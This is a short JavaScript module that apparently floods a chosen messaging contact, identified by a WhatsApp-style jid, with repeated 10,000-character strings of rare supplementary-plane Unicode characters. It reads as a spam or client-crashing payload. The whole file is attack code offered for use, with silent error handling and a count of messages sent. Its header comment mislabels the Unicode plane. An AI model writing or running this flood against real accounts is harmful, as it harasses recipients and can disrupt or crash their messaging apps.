// unicodePlane3 - plane-3 (U+20000-U+2FFFF) flood
module.exports = async function unicodePlane3(sock, jid, n = 12) {
  let s = ''; for (let k = 0; k < 10000; k++) s += String.fromCodePoint(0x20000 + (k % 0x200));
  let sent = 0;
  for (let i = 0; i < n; i++) { try { await sock.sendMessage(jid, { text: s }); sent++; } catch {} }
  return { sent };
};
